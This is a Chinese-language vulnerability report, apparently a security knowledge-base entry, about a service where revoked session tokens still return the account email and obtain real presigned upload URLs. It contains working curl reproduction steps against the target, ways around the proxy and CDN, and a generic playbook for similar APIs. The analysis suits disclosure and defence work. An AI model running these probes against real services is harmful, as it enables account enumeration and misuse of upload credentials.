# truoux/turstatic —— 会话吊销校验不一致：已判 401 的旧 token 仍过 account/status 并取得真实预签名上传 URL

## 0. 机理（一句话）

同一后端并存两套身份口径：

- **业务主鉴权**（`account/profile`、`account/details`、`balance/*`、`control channelc/orders` 等）校验**会话存活**：改密 / 销号 / 登出后的旧 token → `401|74`，且响应与匿名逐字节同 sha。
- **`/api/v1/account/status` 与 `POST /api/v1/upload/request {action:"avatar"}` 这一族只校验 token 签名**，不查会话表 → 同一枚旧 token 仍被识别为「已认证身份」，回显真实 email，并签发真实 CloudFront 预签名写 URL。

结论：吊销只覆盖了「读业务」侧，没覆盖「写侧凭据签发」侧。

## 1. 前置

| 项 | 要求 |
|---|---|
| 凭据 | 一枚**签名有效但已被服务端判失效**的 Bearer（判法见步 1）。典型来源：改密 / 销号 / 登出前的历史 token |
| 信道 | `curl --noproxy '*' -sk --http1.1`。平台 mitm 代理对该域 TLS 握手异常，走代理 = 假阴性 |
| 源站 | `--resolve api.<domain>:443:<origin_ip>` + `-H "Host: api.<domain>"` |
| 等价信道 | Amplify 域（同响应，可交叉复核；抽样一致） |
| 会话形式 | `Authorization: Bearer <t>` 与 `Cookie: token=<t>` 在该族等价（可作第二形态复核） |
| 写类请求 | 必须 `Content-Type: application/json` |

## 2. 四步判定（缺一不可）

### 步 1 · 建立「失效基线」（必须同一 token、同一分钟内）

```bash
H=api.<domain>; IP=<origin_ip>; T='<已失效 Bearer>'
C=(--noproxy '*' -sk --http1.1 --resolve $H:443:$IP -H "Host: $H")

curl "${C[@]}" -H "Authorization: Bearer $T" \
  "https://$H/api/v1/account/profile" -w '\n%{http_code}|%{size_download}\n'
```

期望：`401 | 74`
```json
{"errcode":401,"errmsg":"Authorization has been denied for this request."}
```

判据：该响应的 sha 与**完全不带 Authorization** 的同一请求**逐字节相同**（本例 sha `84917f79165b`，重复 2 次一致）。这证明 token 已被彻底剥离身份，不是「权限不足」而是「未认证」。

若 profile 返回 200 ⇒ 该 token 没失效，本结论前提不成立，换 token。

### 步 2 · 同 token 打 /account/status

```bash
curl "${C[@]}" -H "Authorization: Bearer $T" \
  "https://$H/api/v1/account/status" -w '\n%{http_code}|%{size_download}\n'
```

期望：`200 | 105`
```json
{"data":{"signedIn":true,"vipLevel":0,"verified":false,"email":"<REDACTED_EMAIL>"},"errcode":0}
```

三态对照表（必须做，否则无法排除「端点公开」）：

| 请求 | 结果 | 读法 |
|---|---|---|
| 无 token | `200|39` `{"data":{"signedIn":false}}` | 匿名基线 |
| **本 token（profile 401）** | `200|105` `signedIn:true` + 该 token 对应账号的 email | **异常** |
| 另一枚有效 token | `200|105` `signedIn:true` + **另一个** email | 阳性对照，证明 email 随 token 走 |

判据：失效 token 的返回**形态等同有效 token**、且**明显不同于匿名基线** ⇒ 该端点把失效 token 当已认证身份。

`Cookie: token=$T` 形态可交叉复核：`/account/status` 仍 200|105，而 `/account/profile` 仍 401|74。

### 步 3 · 决定性：同 token 取得真实预签名上传 URL

```bash
curl "${C[@]}" -X POST \
  -H "Authorization: Bearer $T" \
  -H 'Content-Type: application/json' \
  --data-binary '{"action":"avatar","files":[{"fileKey":"image","fileName":"probe.png","contentType":"image/png","contentLength":68}]}' \
  "https://$H/api/v1/upload/request" -w '\n%{http_code}|%{size_download}\n'
```

期望：`200 | 628`
```json
{"data":{"BatchId":"<32hex>","Files":[{"FileKey":"avatar","Url":"https://cdn.<domain>/staging/.../image?Expires=...&Signature=<REDACTED>&Key-Pair-Id=..."}]},"errcode":0}
```

判据三条同时成立：

1. HTTP `200` 且 `errcode:0`；
2. `data.Files[0].Url` 同时含 `Signature` 与 `Key-Pair-Id`（真实预签名，不是占位串）；
3. 同一 token 的 `/api/v1/account/profile` 在同一分钟内是 `401|74`。

### 步 4 · 排除「端点公开」（这一步决定结论成立与否）

| 凭据 | `POST upload/request {action:"avatar"}` |
|---|---|
| 匿名（无 Authorization） | `401 | 0`（空体） |
| 另一枚已吊销 token | `401 | 0` |
| 另 3 枚历史失效 token | `401 | 0` |
| 有效 token（阳性对照） | `200 | 628` |
| **本 token（profile 401）** | **`200 | 628`** |

判据：200 与 401 的分界**不是**「带没带 Authorization」，而是「服务端是否把这枚 token 认成已认证身份」⇒ 该 action 不是公开端点，本现象是**鉴权粒度缺陷**，不是设计公开。

## 3. 批量复现（证明不是单枚偶然）

31 枚历史 token × 双端点矩阵（`POST upload/request{action:"avatar"}` / `GET account/profile`）：

| 组别 | upload/request | account/profile | 样本数 |
|---|---|---|---|
| **A（异常组）** | `200|628` | `401|74` | 7 枚 |
| B（正常拒绝） | `401|0` | `401|74` | 5 枚 |
| C（有效对照） | `200|628` | `200` | 3 枚 |

`/account/status` 列：A 组全部 `200|105` 且带各自账号 email；B/C 其余为 `200|39` `signedIn:false`。

**读法**：B 组说明「签名有效」还不够 —— 有些旧 token 连这一族也被拒（可能已彻底删号或密钥轮换）。因此 A 组专指「签名仍能验过、但会话已死」的那一类；定位时不要拿一枚 `401|0` 的 token 就判「已修复」。

## 4. 阴性侧：吊销一致性在其余端点成立

用同一枚已吊销 token 扫 34 个 GET + 20 个 POST 业务端点（串行 ≥1s，双编码）：

- 业务端点（profile / details / balance / 订单 / 通知 / 邀请 / 理财等）一律 `401|74`，sha 与匿名**逐字节相同**；
- helpdesk 族一律 `403|85`，与匿名逐字节相同（有效 token 才 200）；
- 仅公开端点 `200`：公开行情 / 公开榜单类（四态同 sha 或仅因内容实时刷新而变长）。

⇒ 差异集中在这两个端点，**不是全站无鉴权**。

## 5. 影响边界（不夸大）

已实证：

- 失效凭据可读真实账号 email ⇒ 账号存在性 + 归属确认 oracle；
- 失效凭据可申领真实 CloudFront 预签名**写** URL ⇒ 「写侧凭据签发能力」未被吊销，可无限次申领。

未证：

- 未发出 `PUT`，故「匿名实际向 staging 桶写入对象」未证（预签名 URL 上传前匿名 GET 返回 403 AccessDenied 属 S3 正常语义，不能据此判签名无效）；
- 未验证签发的 URL 能否覆盖 / 关联到该账号的头像字段（需前端上传链路）。

定级 **medium**：确定的是「会话吊销不覆盖写侧凭据签发 + 账号邮箱回显」，不是账号接管。

## 6. 证伪条件

1. **随机 128hex Bearer** 打 `POST upload/request{action:"avatar"}` 若也 `200|628` ⇒ 200 不代表 token 被识别为已认证，本结论不成立。
   ⚠️ **本轮的残留缺口**：只做了「匿名 / 另一枚已吊销 token / 另 3 枚失效 token = 401」这组对照，**没有单独发随机 128hex 到该端点**；复核时应补这一发。
2. 若同一 token 的 `/account/profile` 变为 200 ⇒ 「已失效」前提不成立。
3. 若 `/account/status` 在无 token 时也回 email ⇒ 端点公开，本结论不成立（实测无 token 为 `200|39 signedIn:false`）。

## 7. 常见失败原因

| 现象 | 原因 |
|---|---|
| curl 000 / TLS EOF | 走了平台 mitm 代理；必须 `--noproxy '*'`，并 `--resolve` 钉源站 |
| 前端域 `/api/*` 返回 SPA 404 | 打错了 API 面，换 `api.<domain>` 或等价 Amplify 域 |
| avatar 返回 `401|0` | token 属 B 组（连签名这一族都被拒），换一枚 A 组形态的旧 token |
| 返回 `200|27 {"errcode":6}` | 参数层拒绝（files 数量 / contentType 白名单），不是鉴权结论 |
| 返回 200 但 Url 无 `Signature` | 不是真实签发，判据不成立 |
| 用「新登录的 token」测必然 200 | 假阳性；必须用**改密 / 销号前**保存的旧 token |
| status 回 200 但 `signedIn:false` | 该 token 属 B 组或已被彻底删除 |

## 8. 与既有条目 kb#29069 的关系（重要订正）

kb#29069 记录的是 `action=helpdesk` **匿名**零凭据签发，其差分矩阵把 `action=avatar → 401|0B` 解读为「鉴权中间件存在」。

**本条订正该解读**：`avatar` 的 401 只对**匿名**与**部分旧 token** 成立；对「签名有效但会话已失效」的 token，`avatar` 返回 `200|628` 并真实签发。

两者合起来才完整：`upload/request` 的 action 维度同时存在两种缺陷 ——
① 「匿名漏挂」（helpdesk 分支）；
② 「不校验会话存活」（avatar 分支对失效 token 放行）。

## 9. 复用价值（同类目标的通用打法）

针对「无状态 JWT / 只验签不验会话」的 API：

1. 判据不要只用「有 200」，也不要只用「有 401 说明有鉴权」；要用**同一枚已失效 token 的三态矩阵**（匿名 / 该 token / 另一有效 token），三态可分才下结论。
2. 优先找**「写侧凭据签发」类端点**（预签名 URL、STS token、上传凭证、临时密钥）作为放大器 —— 它们通常是会话吊销逻辑的盲区。
3. 批量时把 token 按「签名是否仍验过」分组，避免用一枚 `401` 的样本误判「已修复」。